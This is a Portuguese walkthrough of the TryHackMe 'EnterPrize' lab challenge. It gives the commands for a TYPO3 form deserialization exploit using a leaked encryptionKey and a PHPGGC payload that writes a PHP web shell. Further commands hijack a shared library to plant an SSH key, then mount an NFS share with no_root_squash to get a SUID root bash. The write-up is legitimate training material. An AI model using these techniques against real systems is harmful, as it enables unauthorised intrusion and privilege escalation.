# EnterPrize

Sala: [EnterPrize](https://tryhackme.com/room/enterprize) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie a Lab Machine e conecte a Kali local à VPN. Substitua `<IP>` pelo endereço de sua instância. Enumere as portas e os virtual hosts: `composer.json` revela TYPO3 e Guzzle, enquanto `maintest.enterprize.thm` hospeda a aplicação relevante.

```bash
IP='<IP>'
nmap -Pn -sV -p- --min-rate 1000 "$IP"
curl -fsS "http://$IP/composer.json"
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  -u "http://$IP/" -H 'Host: FUZZ.enterprize.thm' -ac
```

## Tarefa 1, pergunta 1 - user.txt

Em `maintest.enterprize.thm`, o backup `typo3conf/LocalConfiguration.old` expõe `encryptionKey`. A página `index.php?id=38` contém o formulário `contactForm-144` com o campo `__state`. O [auxiliar do formulário](scripts/enterprize_exploit.py) lê a chave da sua instância, troca o estado por um objeto serializado, assina-o com HMAC-SHA1 e confirma o arquivo criado. Esse caminho usa a desserialização do formulário descrita na [pesquisa técnica da Synacktiv](https://www.synacktiv.com/en/publications/typo3-leak-to-remote-code-execution.html).

```bash
curl -fsS -H 'Host: maintest.enterprize.thm' \
  "http://$IP/typo3conf/LocalConfiguration.old" | grep encryptionKey
curl -fsS -H 'Host: maintest.enterprize.thm' \
  "http://$IP/index.php?id=38" | grep -E 'contactForm-144|__state'
git clone https://github.com/ambionics/phpggc.git /tmp/enterprize-phpggc
```

Prepare `ep-shell.php` como arquivo PHP **de uma única linha**, com espaço após `<?php`, que execute o parâmetro `cmd` da requisição. Na instância examinada, quebras de linha foram gravadas como `\n` literal pelo gadget e impediram a execução. Gere o objeto de escrita de arquivo com `Guzzle/FW1`; a versão atual do PHPGGC com PHP 8 funcionou no teste.

```bash
php /tmp/enterprize-phpggc/phpggc -b --fast-destruct Guzzle/FW1 \
  /var/www/html/public/fileadmin/_temp_/ep84.php ep-shell.php > ep-payload.b64
python3 scripts/enterprize_exploit.py "$IP" ep-payload.b64 \
  --shell-url /fileadmin/_temp_/ep84.php
```

O POST pode responder HTTP 500 depois de gravar o arquivo. Verifique a resposta do teste `id` do auxiliar: ela deve identificar `www-data`. Para consultar o alvo, use o cabeçalho `Host` e o parâmetro `cmd` no arquivo enviado.

```bash
remote() {
  curl -sSG -H 'Host: maintest.enterprize.thm' \
    --data-urlencode "cmd=$*" "http://$IP/fileadmin/_temp_/ep84.php"
}
remote 'ls -la /home/john/develop'
remote 'ldd /home/john/develop/myapp'
remote 'ls -l /etc/ld.so.conf.d/x86_64-libc.conf'
```

`myapp` carrega `libcustom.so`. O link em `ld.so.conf.d` aponta para `/home/john/develop/test.conf`, em um diretório gravável por `www-data`. A tarefa agendada atualiza o cache de bibliotecas e executa `myapp` como `john`. O [modelo C](scripts/enterprize_libcustom.c) implementa `do_ping`, copia a flag de usuário para um arquivo legível e instala uma chave SSH pública temporária de sua escolha.

```bash
ssh-keygen -q -t ed25519 -N '' -f ep-john-key
python3 - <<'PY'
from pathlib import Path
template = Path('scripts/enterprize_libcustom.c').read_text()
pubkey = Path('ep-john-key.pub').read_text().strip()
Path('ep-libcustom.c').write_text(template.replace('SSH_PUBLIC_KEY_HERE', pubkey))
PY
gcc -shared -fPIC -o libcustom.so ep-libcustom.c
strip libcustom.so
base64 -w0 libcustom.so > ep-libcustom.b64
python3 scripts/enterprize_stage_lib.py "$IP" ep-libcustom.b64 \
  --shell-url /fileadmin/_temp_/ep84.php
```

O [auxiliar de envio](scripts/enterprize_stage_lib.py) divide o arquivo codificado em partes pequenas, recompõe a biblioteca no diretório de `john` e escreve o caminho em `test.conf`. Aguarde a execução agendada; nesta instância, ocorreu a cada dois minutos. Confirme que `ldd` passou a indicar a nova biblioteca e leia a flag copiada. A chave também permite entrar por SSH.

```bash
remote 'ldd /home/john/develop/myapp'
remote 'cat /home/john/develop/ep-user.txt'
ssh -i ep-john-key -o StrictHostKeyChecking=accept-new john@"$IP" \
  'cat /home/john/user.txt'
```

Resposta: `THM{a99...}`

## Tarefa 2, pergunta 1 - root.txt

`/etc/exports` anuncia `/var/nfs` somente para `localhost`, com `no_root_squash`. Encaminhe a porta NFS pelo SSH de `john` e monte a exportação como root na Kali. Copie o Bash **do próprio alvo** para evitar incompatibilidade entre versões de bibliotecas. Atribua root e o bit SUID à cópia no compartilhamento. Ao executar a cópia com `-p` no alvo, confirme `euid=0` e leia `root.txt`.

```bash
ssh -i ep-john-key john@"$IP" 'cat /etc/exports'
ssh -fN -i ep-john-key -o ExitOnForwardFailure=yes \
  -L 127.0.0.1:12049:127.0.0.1:2049 john@"$IP"
sudo mkdir -p ep-nfs
sudo mount -t nfs -o vers=4,proto=tcp,port=12049,nolock \
  127.0.0.1:/var/nfs ep-nfs
scp -i ep-john-key john@"$IP":/bin/bash ./ep-target-bash
sudo cp ep-target-bash ep-nfs/ep-bash
sudo chown root:root ep-nfs/ep-bash
sudo chmod 4755 ep-nfs/ep-bash
ssh -i ep-john-key john@"$IP" \
  '/var/nfs/ep-bash -p -c "id; cat /root/root.txt"'
```

Remova os arquivos temporários do compartilhamento, desmonte-o e encerre o túnel SSH e a Lab Machine.

Resposta: `THM{568...}`

## Arquivos auxiliares

- [enterprize_exploit.py](scripts/enterprize_exploit.py): calcula o HMAC do formulário e confirma a execução PHP.
- [enterprize_libcustom.c](scripts/enterprize_libcustom.c): modelo de biblioteca carregada pelo aplicativo de `john`.
- [enterprize_stage_lib.py](scripts/enterprize_stage_lib.py): envia a biblioteca em partes pelo shell PHP e configura o caminho do carregador.
